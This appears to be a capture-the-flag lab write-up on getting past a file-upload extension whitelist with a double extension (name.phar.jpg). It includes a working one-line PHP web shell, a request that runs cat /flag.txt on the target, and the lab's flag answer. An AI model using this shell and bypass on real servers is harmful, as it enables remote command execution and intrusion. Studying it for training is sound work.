---
order: 6
---


We have one question in this section

![[Pasted image 20261212235103.png]]

First, we need to grab normal upload.php request and send our file name to identify which extensions whitelisted, this our wordlist [php extentions](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst)

We identified some whitelisted extensions like (<span style="color: red; font-weight:bold;">jpg, gif, png</span>), we got that from this result 

![[1.jpg]]


And if we tried upload file.php, we got 

```
Extension not allowed
```

then if we used .phar like previous section instead of .php extension, we got

```
Only images allowed
```

so, we can try to upload double extension trick, I'll set filename to 

```
name.phar.jpg
```

and it's content to 

```php
<?php system($_REQUEST['cmd']); ?>
```

then got..

```
Successfully file uploaded
```


now we can visit our file to it's executed

```php
http://TARGET_IP/profile_images/name.phar.jpg?cmd=cat%20/flag.txt
```


![](file:///C:/Users/pc/AppData/Local/Microsoft/Windows/Clipboard/HistoryData/%7B93863309-F9A0-4EF2-B013-B3ED65CCF0D2%7D/%7B5C08C989-1351-4F21-A6C3-86F563844ACC%7D/ResourceMap/%7BB960EFA0-AA7B-43F8-B03B-B5C1EA408DC7%7D)

the answer is: <span style="color:yellow; font-size:20px;">HTB{1_wh7131l57_my53lf}</span>